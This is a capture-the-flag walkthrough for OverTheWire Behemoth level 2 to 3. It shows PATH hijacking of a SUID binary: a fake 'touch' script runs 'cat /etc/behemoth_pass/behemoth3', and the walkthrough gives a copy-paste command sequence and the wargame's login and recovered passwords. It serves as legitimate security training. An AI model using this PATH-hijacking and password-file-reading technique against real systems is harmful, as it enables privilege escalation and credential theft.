---
title: "OverTheWire Behemoth — Level 2 → 3"
description: "A step by step tutorial for OverTheWire Behemoth Level 2 → 3."
pubDate: "2024-09-02"
slug: "overTheWire-Behemoth-Level-2-to-3"
category: "Pwn"
series: "behemoth"
seriesOrder: 3
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "priv-esc", "suid", "ltrace-strace", "ssh"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth3.html"
comments: true
readingTime: 2
---

## Login

Log in as **behemoth2** using the password you obtained from Level 1 → 2.

```bash
ssh behemoth2@behemoth.labs.overthewire.org -p 2221
# password: eimahquuof
````

---

## Task

The binary **`/behemoth/behemoth2`** uses `system("touch <pid>")`.
Our goal is to hijack the program’s call to `touch` so that it runs our own script instead, revealing the password for **behemoth3**.

---

## A little bit of Theory

* `system()` looks up executables according to the **\$PATH** environment variable.
* If we put our own directory first in `$PATH` and create a fake `touch` binary, the program will execute ours.
* This is known as a **PATH hijacking attack**.
* Our fake `touch` just calls `cat /etc/behemoth_pass/behemoth3`.

---

## Solution

1. **Confirm program behavior with ltrace**

   ```bash
   ltrace ./behemoth2
   ```

   You’ll see a call like:

   ```
   system("touch 17924")
   ```

   confirming it tries to execute `touch`.

2. **Create a fake `touch`**

   ```bash
   mkdir /tmp/fake
   cd /tmp/fake
   echo "cat /etc/behemoth_pass/behemoth3" > touch
   chmod 777 touch
   ```

3. **Prepend our directory to PATH**

   ```bash
   export PATH=/tmp/fake:$PATH
   ```

4. **Run the vulnerable binary**

   ```bash
   /behemoth/behemoth2
   ```

   Since `$PATH` points to our fake script first, it executes our `touch`, which prints the next password.

---

## Password

> This is the password from my run; if yours differs, use the one your terminal printed.

```
nietiediel
```

---

## Troubleshooting

* **Still calling real touch** → Make sure `/tmp/fake` is the **first** entry in `$PATH`.
* **Permission denied** → Ensure your fake `touch` is executable (`chmod +x touch`).
* **No output** → Your fake script must only contain:
  `cat /etc/behemoth_pass/behemoth3`

---

## Copy-paste quick run (one shot)

```bash
ssh behemoth2@behemoth.labs.overthewire.org -p 2221
# password: eimahquuof

mkdir /tmp/fake && cd /tmp/fake
echo "cat /etc/behemoth_pass/behemoth3" > touch
chmod 777 touch
export PATH=/tmp/fake:$PATH

/behemoth/behemoth2
# → should print password for behemoth3
```

---

**Congrats 🎉** You hijacked the `system()` call by overriding `$PATH`, tricked the binary into running your fake `touch`, and obtained the password for **behemoth3**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

